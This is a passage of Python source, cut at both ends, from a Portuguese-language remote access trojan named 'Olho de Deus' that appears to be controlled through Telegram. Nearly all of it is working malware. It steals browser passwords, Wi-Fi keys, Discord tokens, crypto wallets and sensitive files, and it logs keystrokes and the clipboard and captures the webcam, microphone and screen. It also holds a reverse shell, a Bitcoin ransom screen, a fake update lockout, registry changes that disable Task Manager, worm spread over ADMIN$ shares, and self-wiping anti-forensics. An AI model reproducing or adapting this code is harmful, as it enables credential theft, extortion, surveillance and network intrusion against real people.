            with open(local_state, "r", encoding="utf-8") as f:
                data = json.load(f)
            encrypted_key = base64.b64decode(data["os_crypt"]["encrypted_key"])
            encrypted_key = encrypted_key[5:]  # Remove 'DPAPI' prefix
            return BrowserStealer._crypt_unprotect(encrypted_key)
        except:
            return None

    @staticmethod
    def decrypt_password(encrypted_data: bytes, master_key: bytes) -> str:
        try:
            if encrypted_data.startswith(b"v10"):
                nonce = encrypted_data[3:15]
                ciphertext = encrypted_data[15:-16]
                tag = encrypted_data[-16:]
                from cryptography.hazmat.primitives.ciphers.aead import AESGCM
                aesgcm = AESGCM(master_key)
                return aesgcm.decrypt(nonce, ciphertext + tag, None).decode("utf-8", errors="ignore")
        except:
            pass
        try:
            decrypted = BrowserStealer._crypt_unprotect(encrypted_data)
            if decrypted:
                return decrypted.decode("utf-8", errors="ignore")
        except:
            pass
        return ""

    @staticmethod
    def steal_all() -> Dict[str, List[Tuple[str, str, str]]]:
        results = {}
        for browser_name, base_path in BrowserStealer.BROWSERS.items():
            if not Path(base_path).exists():
                continue
            profiles = [d for d in Path(base_path).iterdir() if d.is_dir() and (d.name == "Default" or d.name.startswith("Profile"))]
            for profile in profiles:
                login_db = profile / "Login Data"
                if not login_db.exists():
                    continue
                try:
                    shutil.copy2(login_db, tempfile.gettempdir() / "temp_login.db")
                    conn = sqlite3.connect(tempfile.gettempdir() / "temp_login.db")
                    cursor = conn.cursor()
                    cursor.execute("SELECT origin_url, username_value, password_value FROM logins")
                    master_key = BrowserStealer.get_master_key(base_path)
                    if not master_key:
                        continue
                    entries = []
                    for url, user, enc_pwd in cursor.fetchall():
                        if user and enc_pwd:
                            pwd = BrowserStealer.decrypt_password(enc_pwd, master_key)
                            entries.append((url, user, pwd))
                    if entries:
                        results[f"{browser_name} ({profile.name})"] = entries
                    conn.close()
                except:
                    pass
                finally:
                    Path(tempfile.gettempdir() / "temp_login.db").unlink(missing_ok=True)
        return results

# ================= ROUBO DE SENHAS WI-FI =================
class WifiStealer:
    @staticmethod
    def get_profiles() -> List[str]:
        try:
            output = subprocess.check_output("netsh wlan show profiles", shell=True, text=True)
            profiles = re.findall(r"Perfil de todos os usuários\s*:\s*(.+)", output)
            return profiles
        except:
            return []

    @staticmethod
    def get_password(profile: str) -> str:
        try:
            output = subprocess.check_output(f'netsh wlan show profile name="{profile}" key=clear', shell=True, text=True)
            match = re.search(r"Conteúdo da Chave\s*:\s*(.+)", output)
            if match:
                return match.group(1).strip()
        except:
            pass
        return ""

    @staticmethod
    def steal_all() -> str:
        profiles = WifiStealer.get_profiles()
        if not profiles:
            return "Nenhum perfil Wi-Fi encontrado."
        lines = []
        for profile in profiles:
            pwd = WifiStealer.get_password(profile)
            lines.append(f"{profile}: {pwd if pwd else '(sem senha ou erro)'}")
        return "\n".join(lines)

# ================= SERVIÇO DE INFORMAÇÕES DO SISTEMA =================
class SystemInfo:
    @staticmethod
    def get_public_ip() -> str:
        try:
            return urllib.request.urlopen("https://api.ipify.org", timeout=5).read().decode().strip()
        except:
            return "Indisponível"

    @staticmethod
    def get_geolocation(ip: str) -> str:
        try:
            data = urllib.request.urlopen(f"https://ipapi.co/{ip}/json/", timeout=10).read().decode()
            info = json.loads(data)
            return f"{info.get('city','?')}, {info.get('region','?')}, {info.get('country_name','?')} ({info.get('country','')})"
        except:
            return "Falha na geolocalização"

    @staticmethod
    def get_hardware() -> str:
        try:
            cpu = platform.processor() or "Desconhecido"
            ram = round(psutil.virtual_memory().total / (1024**3), 2)
            gpu = "Indisponível"
            try:
                import wmi; c = wmi.WMI()
                for gpu_info in c.Win32_VideoController(): gpu = gpu_info.Name; break
            except:
                pass
            return f"CPU: {cpu}\nRAM: {ram} GB\nGPU: {gpu}"
        except:
            return "Falha ao obter hardware"

    @staticmethod
    def get_installed_browsers() -> List[str]:
        browsers = []
        paths = [
            (r"C:\Program Files\Google\Chrome\Application\chrome.exe", "Chrome"),
            (r"C:\Program Files (x86)\Google\Chrome\Application\chrome.exe", "Chrome"),
            (r"C:\Program Files\Microsoft\Edge\Application\msedge.exe", "Edge"),
            (r"C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe", "Edge"),
            (r"C:\Program Files\BraveSoftware\Brave-Browser\Application\brave.exe", "Brave"),
            (r"C:\Program Files\Opera\launcher.exe", "Opera"),
            (r"C:\Program Files\Vivaldi\Application\vivaldi.exe", "Vivaldi"),
        ]
        for p, name in paths:
            if os.path.exists(p):
                browsers.append(name)
        return browsers

    @staticmethod
    def get_full_report() -> str:
        ip = SystemInfo.get_public_ip()
        loc = SystemInfo.get_geolocation(ip) if ip != "Indisponível" else "Localização desconhecida"
        hw = SystemInfo.get_hardware()
        user = os.getlogin(); pc = PC_NAME
        os_version = f"{platform.system()} {platform.release()} ({platform.version()})"
        browsers = ", ".join(SystemInfo.get_installed_browsers()) or "Nenhum"
        discord_token = steal_discord_token()
        token_str = f"\n🎮 Discord Token: `{discord_token}`" if discord_token else ""
        return (
            f"👁️ **Olho de Deus - Relatório Inicial**\n"
            f"🖥️ PC: {pc}\n"
            f"👤 Usuário: {user}\n"
            f"🔢 IP: {ip}\n"
            f"📍 Localização: {loc}\n"
            f"💻 SO: {os_version}\n"
            f"🔧 Hardware:\n{hw}\n"
            f"🌐 Navegadores instalados: {browsers}"
            f"{token_str}\n"
            f"⏰ Data/Hora: {datetime.now().strftime('%d/%m/%Y %H:%M:%S')}"
        )

# ================= SERVIÇOS DE PERTURBAÇÃO VISUAL (BLACKSCREEN, WALLPAPER, SPAM MOUSE, SOM CLIQUE) =================
class BlackScreenService:
    def __init__(self):
        self._root = None
        self._running = False
    def start(self):
        if self._running: return
        self._running = True
        threading.Thread(target=self._run, daemon=True).start()
    def _run(self):
        self._root = Tk()
        self._root.attributes('-fullscreen', True, '-topmost', True)
        self._root.overrideredirect(True)
        self._root.configure(bg="black")
        self._root.protocol("WM_DELETE_WINDOW", lambda: None)
        self._root.bind("<Key>", lambda e: "break")
        self._root.focus_force()
        Label(self._root, text="☠️ OLHO DE DEUS VIGIA ☠️\nSua tela foi bloqueada",
              fg="red", bg="black", font=("Arial", 24, "bold")).place(relx=0.5, rely=0.4, anchor="center")
        spam = ["Você está sendo observado", "O Olho de Deus vê tudo", "Não adianta resistir", "Preparado para o Juízo"]
        labels = []
        for _ in range(30):
            lbl = Label(self._root, text=random.choice(spam), fg="gray", bg="black", font=("Arial", 10))
            lbl.place(relx=random.random(), rely=random.random(), anchor="center")
            labels.append(lbl)
        def animate():
            if not self._running: self._root.destroy(); return
            for lbl in labels:
                lbl.place(relx=random.random(), rely=random.random())
                lbl.config(fg=random.choice(["gray", "red", "green", "orange"]))
            self._root.after(1000, animate)
        animate()
        self._root.mainloop()
    def stop(self):
        self._running = False
        if self._root: self._root.after(0, self._root.destroy)

class WallpaperPersistenteService:
    def __init__(self, image_path: str):
        self._root = None
        self._running = False
        self._image_path = image_path
    def start(self):
        if self._running: return
        self._running = True
        threading.Thread(target=self._run, daemon=True).start()
    def _run(self):
        self._root = Tk()
        self._root.attributes('-fullscreen', True, '-topmost', True)
        self._root.overrideredirect(True)
        self._root.configure(bg="black")
        self._root.protocol("WM_DELETE_WINDOW", lambda: None)
        self._root.bind("<Key>", lambda e: "break")
        self._root.focus_force()
        try:
            img = Image.open(self._image_path)
            img = img.resize((self._root.winfo_screenwidth(), self._root.winfo_screenheight()), Image.Resampling.LANCZOS)
            photo = ImageTk.PhotoImage(img)
            label = Label(self._root, image=photo)
            label.image = photo
            label.pack(fill="both", expand=True)
        except:
            Label(self._root, text="🖼️ OLHO DE DEUS", fg="white", bg="black", font=("Arial", 30, "bold")).place(relx=0.5, rely=0.5, anchor="center")
        def check():
            if not self._running: self._root.destroy(); return
            self._root.attributes('-topmost', True)
            self._root.focus_force()
            self._root.after(500, check)
        check()
        self._root.mainloop()
    def stop(self):
        self._running = False
        if self._root: self._root.after(0, self._root.destroy)

class SpamMouseService:
    def __init__(self):
        self._running = False
    def start(self):
        if self._running: return
        self._running = True
        def run():
            while self._running:
                ctypes.windll.user32.SetCursorPos(random.randint(0, 1920), random.randint(0, 1080))
                time.sleep(random.uniform(0.1, 0.3))
        threading.Thread(target=run, daemon=True).start()
    def stop(self):
        self._running = False

class SomCliqueService:
    def __init__(self):
        self._running = False
    def start(self):
        if self._running: return
        self._running = True
        def run():
            while self._running:
                if keyboard.is_pressed('left') or keyboard.is_pressed('right'):
                    winsound.Beep(random.randint(400, 1200), 50)
                time.sleep(0.1)
        threading.Thread(target=run, daemon=True).start()
    def stop(self):
        self._running = False

class ScreenshotService:
    @staticmethod
    def capture() -> bytes:
        with mss.mss() as sct:
            img = sct.grab(sct.monitors[1])
            buf = io.BytesIO()
            Image.frombytes("RGB", img.size, img.bgra, "raw", "BGRX").save(buf, format="PNG")
            return buf.getvalue()

class StealService:
    EXTENSIONS = {".txt", ".docx", ".xlsx", ".pdf", ".csv", ".log", ".json", ".xml"}
    KEYWORDS = ["password", "senha", "chave", "token", "login", "email", "bitcoin", "wallet"]
    EMAIL_REGEX = re.compile(r'[a-zA-Z0-9._%+-]+@[a-zA-Z0-9.-]+\.[a-zA-Z]{2,}')
    @staticmethod
    def collect(target_dirs: List[Path]) -> Path:
        tmp = tempfile.NamedTemporaryFile(mode="w", delete=False, suffix=".txt", encoding="utf-8")
        out_path = Path(tmp.name)
        with tmp as f:
            f.write("═" * 60 + f"\n📁 DADOS SENSÍVEIS - {datetime.now()}\n" + "═" * 60 + "\n")
            for root_dir in target_dirs:
                if not root_dir.exists(): continue
                for filepath in root_dir.rglob("*"):
                    if filepath.suffix.lower() not in StealService.EXTENSIONS: continue
                    try: content = filepath.read_text(encoding="utf-8", errors="ignore")
                    except: continue
                    found_kw = [kw for kw in StealService.KEYWORDS if kw.lower() in content.lower()]
                    found_emails = StealService.EMAIL_REGEX.findall(content)
                    if found_kw or found_emails:
                        f.write(f"\n📄 {filepath}\n")
                        if found_emails: f.write(f"📧 {', '.join(found_emails[:10])}\n")
                        if found_kw: f.write(f"🔑 {', '.join(set(found_kw))}\n")
                        for line in content.splitlines():
                            for kw in found_kw:
                                if kw.lower() in line.lower():
                                    f.write(f" ➤ [{kw}] {line.strip()[:300]}\n")
                                    break
            f.write("═" * 60 + "\n")
        return out_path

class ScreenRecorderService:
    @staticmethod
    def record(duration: int = 180, output_dir: Path = SCREEN_RECORDINGS_DIR) -> Optional[Path]:
        if not CV2_AVAILABLE: return None
        output_dir.mkdir(parents=True, exist_ok=True)
        timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
        output_file = output_dir / f"gravacao_{timestamp}.mp4"
        try:
            fourcc = cv2.VideoWriter_fourcc(*'mp4v')
            out = cv2.VideoWriter(str(output_file), fourcc, 10.0, (1920, 1080))
            start = time.time()
            with mss.mss() as sct:
                monitor = sct.monitors[1]
                while time.time() - start < duration:
                    img = sct.grab(monitor)
                    frame = np.array(Image.frombytes("RGB", img.size, img.bgra, "raw", "BGRX"))
                    frame = cv2.cvtColor(frame, cv2.COLOR_RGB2BGR)
                    if frame.shape[1] > 1920: frame = cv2.resize(frame, (1920, 1080))
                    out.write(frame)
            out.release()
            return output_file
        except: return None

class MonitorService:
    @staticmethod
    def desligar():
        ctypes.windll.user32.SendMessageW(0xFFFF, 0x0112, 0xF170, 2)
        state.monitor_off = True
    @staticmethod
    def ligar():
        ctypes.windll.user32.mouse_event(0x0001, 0, 0, 0, 0)
        state.monitor_off = False

class ProcessService:
    @staticmethod
    def listar() -> str:
        lines = []
        for proc in psutil.process_iter(['pid', 'name', 'memory_info']):
            try:
                mem = proc.info['memory_info'].rss // (1024*1024) if proc.info['memory_info'] else 0
                lines.append(f"{proc.info['pid']:6} {proc.info['name'][:30]:30} {mem:5} MB")
            except: pass
        return "\n".join(lines[:50])

    @staticmethod
    def matar(pid: int):
        try:
            psutil.Process(pid).kill()
            return True
        except:
            return False

class KeyBlocker:
    _running = False
    @staticmethod
    def start():
        if KeyBlocker._running: return
        KeyBlocker._running = True
        threading.Thread(target=KeyBlocker._block, daemon=True).start()
        state.teclas_bloqueadas = True
    @staticmethod
    def _block():
        try:
            for path, name, value in [
                (r"Software\Microsoft\Windows\CurrentVersion\Policies\Explorer", "NoWinKeys", 1),
                (r"Software\Microsoft\Windows\CurrentVersion\Policies\System", "DisableTaskMgr", 1),
                (r"Software\Microsoft\Windows\CurrentVersion\Policies\System", "DisableLockWorkstation", 1),
                (r"Software\Microsoft\Windows\CurrentVersion\Policies\System", "DisableChangePassword", 1)
            ]:
                key = winreg.CreateKey(winreg.HKEY_CURRENT_USER, path)
                winreg.SetValueEx(key, name, 0, winreg.REG_DWORD, value)
                winreg.CloseKey(key)
        except: pass
        while KeyBlocker._running: time.sleep(1)
    @staticmethod
    def stop():
        KeyBlocker._running = False
        try:
            for path, name in [
                (r"Software\Microsoft\Windows\CurrentVersion\Policies\Explorer", "NoWinKeys"),
                (r"Software\Microsoft\Windows\CurrentVersion\Policies\System", "DisableTaskMgr"),
                (r"Software\Microsoft\Windows\CurrentVersion\Policies\System", "DisableLockWorkstation"),
                (r"Software\Microsoft\Windows\CurrentVersion\Policies\System", "DisableChangePassword")
            ]:
                key = winreg.OpenKey(winreg.HKEY_CURRENT_USER, path, 0, winreg.KEY_SET_VALUE)
                winreg.DeleteValue(key, name)
                winreg.CloseKey(key)
        except: pass
        state.teclas_bloqueadas = False

class MicrophoneRecorder:
    @staticmethod
    def record(duration=30, output_path=None):
        if not AUDIO_AVAILABLE: return None
        if output_path is None:
            output_path = Path(tempfile.gettempdir()) / f"audio_{datetime.now().strftime('%Y%m%d_%H%M%S')}.wav"
        CHUNK = 1024; FORMAT = pyaudio.paInt16; CHANNELS = 1; RATE = 44100
        p = pyaudio.PyAudio()
        stream = p.open(format=FORMAT, channels=CHANNELS, rate=RATE, input=True, frames_per_buffer=CHUNK)
        frames = [stream.read(CHUNK) for _ in range(0, int(RATE / CHUNK * duration))]
        stream.stop_stream(); stream.close(); p.terminate()
        wf = wave.open(str(output_path), 'wb')
        wf.setnchannels(CHANNELS); wf.setsampwidth(p.get_sample_size(FORMAT)); wf.setframerate(RATE)
        wf.writeframes(b''.join(frames)); wf.close()
        return output_path

class WebcamService:
    @staticmethod
    def snapshot() -> Optional[bytes]:
        if not CV2_AVAILABLE: return None
        cap = cv2.VideoCapture(0)
        if not cap.isOpened(): return None
        ret, frame = cap.read(); cap.release()
        if not ret: return None
        _, buf = cv2.imencode('.jpg', frame)
        return buf.tobytes()

class ReverseShell:
    _thread = None; _running = False
    @staticmethod
    def start(host="127.0.0.1", port=4444):
        if ReverseShell._running: return
        ReverseShell._running = True
        def _shell():
            try:
                s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                s.connect((host, port))
                while ReverseShell._running:
                    data = s.recv(1024).decode()
                    if not data: break
                    if data.strip().lower() == 'exit': break
                    proc = subprocess.Popen(data, shell=True, stdout=subprocess.PIPE, stderr=subprocess.PIPE, stdin=subprocess.PIPE)
                    stdout, stderr = proc.communicate()
                    s.send(stdout + stderr)
                s.close()
            except: pass
            finally: ReverseShell._running = False
        ReverseShell._thread = threading.Thread(target=_shell, daemon=True)
        ReverseShell._thread.start()
    @staticmethod
    def stop(): ReverseShell._running = False

class TecladoTrollService:
    _running = False
    @staticmethod
    def start():
        if TecladoTrollService._running or not KEYBOARD_AVAILABLE: return
        TecladoTrollService._running = True
        def _troll():
            frases = ["Você está sendo observado", "OLHO DE DEUS te vigia", "Arrependa-se",
                      "Seus passos são monitorados", "O fim está próximo", "HAHAHAHA", "Tchau tchau arquivos"]
            while TecladoTrollService._running:
                time.sleep(random.uniform(5, 15))
                try: keyboard.write(random.choice(frases) + "\n")
                except: pass
        threading.Thread(target=_troll, daemon=True).start()
        state.teclado_troll_active = True
    @staticmethod
    def stop():
        TecladoTrollService._running = False
        state.teclado_troll_active = False

class USBService:
    @staticmethod
    def disable():
        try:
            subprocess.run(["powershell", "-Command", "Get-PnpDevice -Class USB | Disable-PnpDevice -Confirm:$false"], capture_output=True)
            state.usb_disabled = True
        except: pass
    @staticmethod
    def enable():
        try:
            subprocess.run(["powershell", "-Command", "Get-PnpDevice -Class USB | Enable-PnpDevice -Confirm:$false"], capture_output=True)
            state.usb_disabled = False
        except: pass

class MeltScreenService:
    def __init__(self):
        self._root = None; self._running = False; self._label = None
    def start(self):
        if self._running or not CV2_AVAILABLE: return
        self._running = True
        threading.Thread(target=self._run, daemon=True).start()
    def _run(self):
        self._root = Tk()
        self._root.attributes('-fullscreen', True, '-topmost', True)
        self._root.overrideredirect(True)
        self._root.configure(bg="black")
        self._root.protocol("WM_DELETE_WINDOW", lambda: None)
        self._root.bind("<Key>", lambda e: "break")
        self._root.focus_force()
        self._label = Label(self._root, bg="black"); self._label.pack(fill="both", expand=True)
        aviso = Label(self._root, text="⚠️ SEU COMPUTADOR FOI DOMINADO ⚠️\nPara recuperação, mande mensagem no Telegram para @Russo9901",
                      fg="red", bg="black", font=("Arial", 20, "bold"))
        aviso.place(relx=0.5, rely=0.5, anchor="center")
        self._update_frame()
    def _update_frame(self):
        if not self._running:
            if self._root: self._root.destroy()
            return
        try:
            with mss.mss() as sct:
                img = sct.grab(sct.monitors[1])
                frame = np.array(Image.frombytes("RGB", img.size, img.bgra, "raw", "BGRX"))
        except: frame = np.zeros((600, 800, 3), dtype=np.uint8)
        h, w = frame.shape[:2]; t = time.time()
        amp = 20 + 10 * np.sin(t * 0.5); freq = 0.02
        x = np.arange(w, dtype=np.float32); y = np.arange(h, dtype=np.float32)
        xv, yv = np.meshgrid(x, y)
        map_y = (yv + amp * np.sin(freq * xv + t)).astype(np.float32)
        map_x = (xv + amp * 0.5 * np.cos(freq * yv * 0.5 + t * 1.3)).astype(np.float32)
        try: distorted = cv2.remap(frame, map_x, map_y, interpolation=cv2.INTER_LINEAR, borderMode=cv2.BORDER_REPLICATE)
        except: distorted = frame
        pil_img = Image.fromarray(distorted)
        self._photo = ImageTk.PhotoImage(pil_img)
        self._label.config(image=self._photo)
        self._root.after(50, self._update_frame)
    def stop(self):
        self._running = False
        if self._root:
            try: self._root.after(0, self._root.destroy)
            except: pass

class MatrixScreenService:
    def __init__(self):
        self._root = None; self._running = False
    def start(self):
        if self._running: return
        self._running = True
        threading.Thread(target=self._run, daemon=True).start()
    def _run(self):
        self._root = Tk()
        self._root.attributes('-fullscreen', True, '-topmost', True)
        self._root.overrideredirect(True)
        self._root.configure(bg="black")
        self._root.protocol("WM_DELETE_WINDOW", lambda: None)
        self._root.bind("<Key>", lambda e: "break")
        self._root.focus_force()
        canvas = Canvas(self._root, bg="black", highlightthickness=0); canvas.pack(fill="both", expand=True)
        frases = ["OLHO DE DEUS", "RUSS018", "VOCÊ ESTÁ SENDO OBSERVADO", "O FIM ESTÁ PRÓXIMO"]
        drops = []
        for _ in range(100):
            x = random.randint(0, 1920); y = random.randint(0, 1080)
            speed = random.randint(5, 20); text = random.choice(frases)
            color = "#00FF00" if random.random() > 0.2 else "#00AA00"
            item = canvas.create_text(x, y, text=text, fill=color, font=("Courier", random.randint(10, 18)))
            drops.append((item, speed, x, y))
        def animate():
            if not self._running: self._root.destroy(); return
            for i, (item, speed, x, y) in enumerate(drops):
                y += speed
                if y > 1100: y = -50; x = random.randint(0, 1920); canvas.itemconfig(item, text=random.choice(frases))
                canvas.coords(item, x, y)
                drops[i] = (item, speed, x, y)
            self._root.after(50, animate)
        animate()
        self._root.mainloop()
    def stop(self):
        self._running = False
        if self._root: self._root.after(0, self._root.destroy)

class GlitchScreenService:
    def __init__(self):
        self._root = None; self._running = False
    def start(self):
        if self._running or not CV2_AVAILABLE: return
        self._running = True
        threading.Thread(target=self._run, daemon=True).start()
    def _run(self):
        self._root = Tk()
        self._root.attributes('-fullscreen', True, '-topmost', True)
        self._root.overrideredirect(True)
        self._root.configure(bg="black")
        self._root.protocol("WM_DELETE_WINDOW", lambda: None)
        self._root.bind("<Key>", lambda e: "break")
        self._root.focus_force()
        label = Label(self._root, bg="black"); label.pack(fill="both", expand=True)
        def animate():
            if not self._running: self._root.destroy(); return
            try:
                with mss.mss() as sct:
                    img = sct.grab(sct.monitors[1])
                    frame = np.array(Image.frombytes("RGB", img.size, img.bgra, "raw", "BGRX"))
                    h, w = frame.shape[:2]; slice_h = random.randint(10, 100)
                    for _ in range(5):
                        y_start = random.randint(0, h - slice_h)
                        offset = random.randint(-100, 100)
                        if offset != 0:
                            slice_img = frame[y_start:y_start+slice_h, :].copy()
                            frame[y_start:y_start+slice_h, :] = np.roll(slice_img, offset, axis=1)
                    if random.random() > 0.5: frame = cv2.convertScaleAbs(frame, alpha=1.5, beta=50)
                    pil_img = Image.fromarray(frame); photo = ImageTk.PhotoImage(pil_img)
                    label.config(image=photo); label.image = photo
            except: pass
            self._root.after(random.randint(50, 200), animate)
        animate()
        self._root.mainloop()
    def stop(self):
        self._running = False
        if self._root: self._root.after(0, self._root.destroy)

class MouseBlockerService:
    _running = False
    @staticmethod
    def start():
        if MouseBlockerService._running: return
        MouseBlockerService._running = True
        state.mouse_blocked = True
        threading.Thread(target=MouseBlockerService._block, daemon=True).start()
    @staticmethod
    def _block():
        while MouseBlockerService._running:
            ctypes.windll.user32.SetCursorPos(960, 540)
            time.sleep(0.05)
    @staticmethod
    def stop():
        MouseBlockerService._running = False
        state.mouse_blocked = False

class RansomMessageService:
    def __init__(self, mensagem_personalizada=None):
        self._root = None; self._running = False
        self._msg = mensagem_personalizada or "SEU COMPUTADOR FOI BLOQUEADO\n\nTodos os seus dados estão criptografados.\nPara obter a chave de recuperação, transfira 1 Bitcoin para o endereço:\n\n1A1zP1eP5QGefi2DMPTfTL5SLmv7DivfNa\n\nApós o pagamento, envie o comprovante para @Russo9901 no Telegram."
    def start(self):
        if self._running: return
        self._running = True
        threading.Thread(target=self._run, daemon=True).start()
    def _run(self):
        self._root = Tk()
        self._root.attributes('-fullscreen', True, '-topmost', True)
        self._root.overrideredirect(True)
        self._root.configure(bg="red")
        self._root.protocol("WM_DELETE_WINDOW", lambda: None)
        self._root.bind("<Key>", lambda e: "break")
        self._root.focus_force()
        Label(self._root, text=self._msg, fg="white", bg="red", font=("Arial", 24, "bold"), justify="center").place(relx=0.5, rely=0.3, anchor="center")
        counter_label = Label(self._root, text="", fg="yellow", bg="red", font=("Arial", 16))
        counter_label.place(relx=0.5, rely=0.7, anchor="center")
        def update_counter():
            if not self._running: self._root.destroy(); return
            minutos = random.randint(0, 23); segundos = random.randint(0, 59)
            counter_label.config(text=f"Tempo restante: {minutos:02d}:{segundos:02d}")
            self._root.after(1000, update_counter)
        update_counter()
        self._root.mainloop()
    def stop(self):
        self._running = False
        if self._root: self._root.after(0, self._root.destroy)

class ClipboardMonitorService:
    _running = False
    _buffer = []
    @staticmethod
    def start():
        if ClipboardMonitorService._running or not CLIPBOARD_AVAILABLE: return
        ClipboardMonitorService._running = True
        def _monitor():
            last = ""
            while ClipboardMonitorService._running:
                try:
                    current = pyperclip.paste()
                    if current != last and current.strip():
                        ClipboardMonitorService._buffer.append(f"[{datetime.now().strftime('%H:%M:%S')}] {current[:500]}")
                        last = current
                except: pass
                time.sleep(2)
        threading.Thread(target=_monitor, daemon=True).start()
        state.clipboard_monitor_active = True
    @staticmethod
    def stop():
        ClipboardMonitorService._running = False
        state.clipboard_monitor_active = False
    @staticmethod
    def get_and_clear() -> str:
        data = "\n".join(ClipboardMonitorService._buffer)
        ClipboardMonitorService._buffer.clear()
        return data

class FakeUpdateService:
    def __init__(self):
        self._root = None; self._running = False
    def start(self):
        if self._running: return
        self._running = True
        threading.Thread(target=self._run, daemon=True).start()
    def _run(self):
        self._root = Tk()
        self._root.attributes('-fullscreen', True, '-topmost', True)
        self._root.overrideredirect(True)
        self._root.configure(bg="#0078D7")
        self._root.protocol("WM_DELETE_WINDOW", lambda: None)
        self._root.bind("<Key>", lambda e: "break")
        Label(self._root, text="Trabalhando em atualizações", fg="white", bg="#0078D7", font=("Arial", 24)).place(relx=0.5, rely=0.3, anchor="center")
        Label(self._root, text="Não desligue o computador. Isso pode levar algum tempo.", fg="white", bg="#0078D7", font=("Arial", 14)).place(relx=0.5, rely=0.4, anchor="center")
        progress = Label(self._root, text="0% concluído", fg="white", bg="#0078D7", font=("Arial", 16))
        progress.place(relx=0.5, rely=0.5, anchor="center")
        def update_progress(p=0):
            if not self._running: self._root.destroy(); return
            p += random.randint(0, 2)
            if p > 100: p = 100
            progress.config(text=f"{p}% concluído")
            if p < 100:
                self._root.after(random.randint(2000, 5000), update_progress, p)
            else:
                Label(self._root, text="Atualizações concluídas. Reiniciando...", fg="white", bg="#0078D7", font=("Arial", 14)).place(relx=0.5, rely=0.6, anchor="center")
        update_progress()
        self._root.mainloop()
    def stop(self):
        self._running = False
        if self._root: self._root.after(0, self._root.destroy)

# ================= NOVO: PROPAGAÇÃO EM REDE (WORM) =================
class NetworkPropagation:
    """Tenta copiar-se para shares ADMIN$ de máquinas na rede e agenda tarefa."""
    @staticmethod
    def spread():
        exe_path = sys.executable if getattr(sys, 'frozen', False) else os.path.abspath(sys.argv[0])
        try:
            output = subprocess.check_output("net view", shell=True, text=True, timeout=10)
            computers = re.findall(r"\\\\([\w-]+)", output)
            for comp in set(computers):
                if comp.upper() == PC_NAME.upper():
                    continue
                try:
                    share = f"\\\\{comp}\\ADMIN$"
                    dest = f"{share}\\temp\\svchost.exe"
                    subprocess.run(f'copy /y "{exe_path}" "{dest}"', shell=True, timeout=5)
                    subprocess.run(f'schtasks /create /tn "WindowsUpdate" /tr "{dest}" /sc ONLOGON /ru SYSTEM /s {comp}', shell=True, timeout=5)
                    logger.info(f"Propagado para {comp}")
                except:
                    pass
        except:
            pass

# ================= CAPTURA COMPLETA (DADOS + CARTEIRAS + SENHAS + WI-FI) =================
class CaptureService:
    @staticmethod
    async def full_capture(context, update):
        try:
            await update.message.reply_text("🔍 Iniciando captura completa (dados sensíveis + carteiras + senhas + Wi‑Fi)...")
            paths = [Path.home() / "Documents", Path.home() / "Desktop", Path.home() / "Downloads"]
            loop = asyncio.get_event_loop()
            texto_path = await loop.run_in_executor(None, StealService.collect, paths)
            wallet_zip = Path(tempfile.gettempdir()) / f"carteiras_{datetime.now().strftime('%Y%m%d_%H%M%S')}.zip"
            wallet_summary = await loop.run_in_executor(None, WalletStealer.steal_all, wallet_zip)
            browser_data = await loop.run_in_executor(None, BrowserStealer.steal_all)
            wifi_data = await loop.run_in_executor(None, WifiStealer.steal_all)

            final_zip = Path(tempfile.gettempdir()) / f"captura_total_{datetime.now().strftime('%Y%m%d_%H%M%S')}.zip"
            with zipfile.ZipFile(final_zip, 'w') as zf:
                if texto_path.exists(): zf.write(texto_path, arcname="dados_sensiveis.txt")
                if wallet_zip.exists() and wallet_zip.stat().st_size > 0:
                    zf.write(wallet_zip, arcname="carteiras_cripto.zip")
                summary_lines = ["CARTEIRAS DESKTOP ENCONTRADAS:"] + wallet_summary.get("wallets", []) + \
                    ["\nEXTENSÕES DE NAVEGADOR:"] + [f"{name}: {paths}" for name, paths in wallet_summary.get("extensions", {}).items()]
                zf.writestr("resumo_carteiras.txt", "\n".join(summary_lines))
                if browser_data:
                    senhas_path = Path(tempfile.gettempdir()) / "senhas_navegadores.txt"
                    with open(senhas_path, "w", encoding="utf-8") as sp:
                        sp.write("SENHAS DOS NAVEGADORES:\n")
                        for browser, entries in browser_data.items():
                            sp.write(f"\n[{browser}]\n")
                            for url, user, pwd in entries:
                                sp.write(f"  {url} | {user} : {pwd}\n")
                    zf.write(senhas_path, arcname="senhas_navegadores.txt")
                zf.writestr("wifi_senhas.txt", wifi_data)
                # Discord token
                disc_token = steal_discord_token()
                if disc_token:
                    zf.writestr("discord_token.txt", disc_token)

            with open(final_zip, "rb") as f:
                await update.message.reply_document(f, filename=final_zip.name, caption="📦 Captura completa (dados + carteiras + senhas + Wi‑Fi + Discord)")
            texto_path.unlink(missing_ok=True); wallet_zip.unlink(missing_ok=True); final_zip.unlink(missing_ok=True)
        except Exception as e:
            await update.message.reply_text(f"❌ Erro na captura: {e}")

# ================= LIMPEZA PROFUNDA (MELHORADA) =================
class DeepCleaner:
    @staticmethod
    def delete_self_on_reboot():
        try:
            if getattr(sys, 'frozen', False):
                exe = Path(sys.executable)
                with open(exe, "rb+") as f:
                    f.seek(0)
                    f.write(os.urandom(os.path.getsize(exe)))
                os.remove(exe)
                ctypes.windll.kernel32.MoveFileExW(str(exe), None, 0x4)
            else:
                script = Path(__file__).resolve()
                with open(script, "rb+") as f:
                    f.seek(0)
                    f.write(os.urandom(os.path.getsize(script)))
                os.remove(script)
        except Exception as e:
            logger.warning(f"Limpeza do executável falhou: {e}")

    @staticmethod
    def wipe_traces():
        for f in [CRYPTO_LOG, STATE_FILE, WALLPAPER_FILE, LOOP_STATE_FILE, TOPIC_MAP_FILE]:
            try:
                if f.exists():
                    with open(f, "rb+") as fh:
                        fh.seek(0)
                        fh.write(os.urandom(os.path.getsize(f)))
                    f.unlink()
            except: pass
        try:
            if SCREEN_RECORDINGS_DIR.exists(): shutil.rmtree(SCREEN_RECORDINGS_DIR, ignore_errors=True)
        except: pass
        startup = Path(os.environ["APPDATA"]) / "Microsoft/Windows/Start Menu/Programs/Startup/olhodedeus.lnk"
        if startup.exists():
            try:
                startup.unlink()
            except: pass

# ================= KEYLOGGER SERVICE =================
class KeyloggerService:
    _running = False
    _buffer = []

    @staticmethod
    def start():
        if KeyloggerService._running or not KEYBOARD_AVAILABLE:
            return
        KeyloggerService._running = True
        def _callback(event):
            if event.event_type == 'down':
                timestamp = datetime.now().strftime("%H:%M:%S")
                KeyloggerService._buffer.append(f"[{timestamp}] {event.name}")
        keyboard.hook(_callback)
        state.keylogger_active = True

    @staticmethod
